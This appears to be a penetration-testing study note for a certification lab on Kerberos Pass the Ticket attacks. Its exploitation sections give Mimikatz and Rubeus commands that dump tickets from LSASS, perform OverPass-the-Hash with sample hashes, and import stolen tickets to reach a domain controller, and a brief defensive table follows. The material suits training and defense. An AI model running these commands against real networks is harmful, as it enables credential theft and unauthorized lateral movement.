```markdown
---
tags:
  - cpts
  - penetration-testing
  - pass-the-ticket
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# Pass the Ticket (PtT) from Windows

> **🎯 Objective:** Understand and execute Pass the Ticket attacks in Active Directory environments.

---

## 📋 Overview

Pass the Ticket (PtT) is a lateral movement technique that leverages stolen Kerberos tickets to impersonate users and access resources. Unlike Pass the Hash, PtT uses the Kerberos authentication protocol for secure ticket-based authentication.

**Key Concepts:**
- **TGT (Ticket Granting Ticket)** - First ticket obtained from KDC
- **TGS (Ticket Granting Service)** - Issues service-specific tickets
- **KDC (Key Distribution Center)** - Domain Controller component issuing tickets
- **LSASS Process** - Windows service managing Kerberos tickets

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Enumerate domain users and groups
net group "Domain Admins" /domain
net user john /domain
```

### Service-Specific Enumeration
```bash
# Check for SMB shares
nmap -p445 --script smb-enum-shares 10.129.164.157
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak Kerberos encryption (RC4) | Increased risk of downgrade attacks | High |
| Lack of ticket lifetime restrictions | Extended window for exploitation | Medium |
| Insufficient monitoring of Kerberos events | Delayed detection of PtT activities | Low |

### Misconfiguration Checklist
- [ ] Weak Kerberos encryption allowed
- [ ] No restrictions on TGT lifetimes
- [ ] Inadequate logging and monitoring

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Mimikatz Ticket Export
```bash
# Launch Mimikatz with debug privileges
mimikatz.exe
privilege::debug

# Export all tickets to current directory
sekurlsa::tickets /export
```

### Attack Vector 2: Rubeus Ticket Export
```cmd
# Dump all tickets as Base64 (easier copy-paste)
Rubeus.exe dump /nowrap
```

### Attack Vector 3: Pass the Key (OverPass the Hash)
#### Using Mimikatz
```bash
mimikatz.exe
privilege::debug

sekurlsa::pth /domain:inlanefreight.htb /user:plaintext /ntlm:3f74aa8f08f712f09cd5177b5c1ce50f
```

#### Using Rubeus
```cmd
# Request TGT using AES256 key
Rubeus.exe asktgt /domain:inlanefreight.htb /user:plaintext /aes256:b21c99fc068e3ab2ca789bccbef67de43791fd911c6e15ead25641a8fda3fe60 /nowrap
```

### Attack Vector 4: Pass the Ticket (PtT)
#### Using Rubeus
```cmd
# Import ticket from file
Rubeus.exe ptt /ticket:[0;6c680]-2-0-40e10000-plaintext@krbtgt-inlanefreight.htb.kirbi

# Verify access
dir \\DC01.inlanefreight.htb\c$
```

#### Using Mimikatz
```cmd
mimikatz.exe
privilege::debug

kerberos::ptt "C:\path\to\[0;6c680]-2-0-40e10000-plaintext@krbtgt-inlanefreight.htb.kirbi"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Launch new CMD with ticket
mimikatz.exe
privilege::debug
kerberos::ptt "ticket.kirbi"
misc::cmd
```

### Persistence & Lateral Movement
```bash
# PowerShell Remoting using PtT
powershell
Enter-PSSession -ComputerName DC01
```

---

## 🗺️ Exam Mental Model

```text
Pass the Ticket (PtT)
- Kerberos Tickets
  - TGT: First ticket obtained from KDC
  - TGS: Service-specific tickets for resource access
- Tools: Mimikatz, Rubeus
- Attack Vectors:
  - OverPass the Hash
  - Pass the Key
  - Pass the Ticket (PtT)
```

> [!SUCCESS] PtT Rule of Thumb
> Use Kerberos tickets to impersonate users and gain access without needing passwords.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| OverPass the Hash | Monitor for unusual TGT requests | Enforce AES encryption only, reduce ticket lifetimes |
| Pass the Ticket (PtT) | Detect unauthorized SMB access | Implement strict RBAC policies, monitor Kerberos traffic |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. PtT leverages stolen Kerberos tickets for impersonation.
> 2. Mimikatz and Rubeus are primary tools for ticket manipulation.
> 3. Monitor Kerberos events for suspicious activity.

---

## 🔗 Related Topics

- [[Pass the Hash]]
- [[Golden Ticket Attack]]
- [[Silver Ticket Attack]]

---

## 🧪 Practice

- [ ] HTB Room: Pass the Ticket
- [ ] CTF Challenge: Kerberos Exploitation
- [ ] Reproduce PtT attack manually without tools
```